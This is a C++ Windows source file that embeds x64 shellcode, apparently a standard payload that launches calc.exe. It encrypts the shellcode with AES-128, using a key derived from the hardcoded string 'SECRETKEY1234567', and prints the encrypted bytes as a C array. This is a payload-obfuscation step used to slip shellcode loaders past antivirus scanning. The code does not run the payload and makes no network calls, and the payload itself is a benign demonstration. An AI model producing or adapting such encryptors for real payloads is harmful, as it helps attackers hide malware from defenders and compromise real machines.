#include <windows.h>
#include <wincrypt.h>
#include <iostream>
#include <vector>
#include <iomanip>

#pragma comment(lib, "advapi32.lib")

void printShellcodeArray(const std::vector<BYTE>& data, DWORD length) {
    std::cout << "unsigned char shellcode[] = \"";
    for (DWORD i = 0; i < length; ++i) {
        std::cout << "\\x" << std::hex << std::setw(2) << std::setfill('0') << (int)data[i];
        if ((i + 1) % 16 == 0 && i + 1 < length)
            std::cout << "\"\n\"";
    }
    std::cout << "\";\n";
}

int main() {
    unsigned char shellcode[] =
        "\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
        "\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
        "\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
        "\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
        "\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
        "\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
        "\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
        "\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
        "\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
        "\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
        "\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
        "\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
        "\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
        "\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
        "\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
        "\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
        "\x6f\x87\xff\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd"
        "\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
        "\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
        "\xd5\x63\x61\x6c\x63\x00";

    DWORD shellcode_len = sizeof(shellcode) - 1;
    std::vector<BYTE> buffer(shellcode, shellcode + shellcode_len);

    size_t padding = (16 - (buffer.size() % 16)) % 16;
    buffer.resize(buffer.size() + padding, 0);

    BYTE key[16] = { 'S','E','C','R','E','T','K','E','Y','1','2','3','4','5','6','7' };
    BYTE iv[16] = { 0 };

    HCRYPTPROV hProv = 0;
    HCRYPTKEY hKey = 0;
    HCRYPTHASH hHash = 0;

    if (!CryptAcquireContext(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) {
        std::cerr << "[-] CryptAcquireContext failed, error: " << GetLastError() << "\n";
        return -1;
    }

    if (!CryptCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash)) {
        std::cerr << "[-] CryptCreateHash failed, error: " << GetLastError() << "\n";
        CryptReleaseContext(hProv, 0);
        return -1;
    }

    if (!CryptHashData(hHash, key, sizeof(key), 0)) {
        std::cerr << "[-] CryptHashData failed, error: " << GetLastError() << "\n";
        CryptDestroyHash(hHash);
        CryptReleaseContext(hProv, 0);
        return -1;
    }

    if (!CryptDeriveKey(hProv, CALG_AES_128, hHash, 0, &hKey)) {
        std::cerr << "[-] CryptDeriveKey failed, error: " << GetLastError() << "\n";
        CryptDestroyHash(hHash);
        CryptReleaseContext(hProv, 0);
        return -1;
    }

    if (!CryptSetKeyParam(hKey, KP_IV, iv, 0)) {
        std::cerr << "[-] CryptSetKeyParam failed, error: " << GetLastError() << "\n";
        CryptDestroyKey(hKey);
        CryptDestroyHash(hHash);
        CryptReleaseContext(hProv, 0);
        return -1;
    }

    DWORD dataLen = (DWORD)buffer.size();
    DWORD bufLen = dataLen;

    while (true) {
        DWORD tempLen = dataLen;
        if (CryptEncrypt(hKey, 0, TRUE, 0, buffer.data(), &tempLen, bufLen)) {
            std::cout << "[+] Shellcode cifrado (" << tempLen << " bytes):\n";
            printShellcodeArray(buffer, tempLen);
            break;
        }
        else {
            DWORD err = GetLastError();
            if (err == ERROR_MORE_DATA) {
                bufLen *= 2;
                buffer.resize(bufLen, 0);
                std::cout << "[*] Buffer ampliado a " << bufLen << " bytes por ERROR_MORE_DATA\n";
            }
            else {
                std::cerr << "[-] CryptEncrypt failed, error: " << err << "\n";
                break;
            }
        }
    }

    CryptDestroyKey(hKey);
    CryptDestroyHash(hHash);
    CryptReleaseContext(hProv, 0);

    return 0;
}
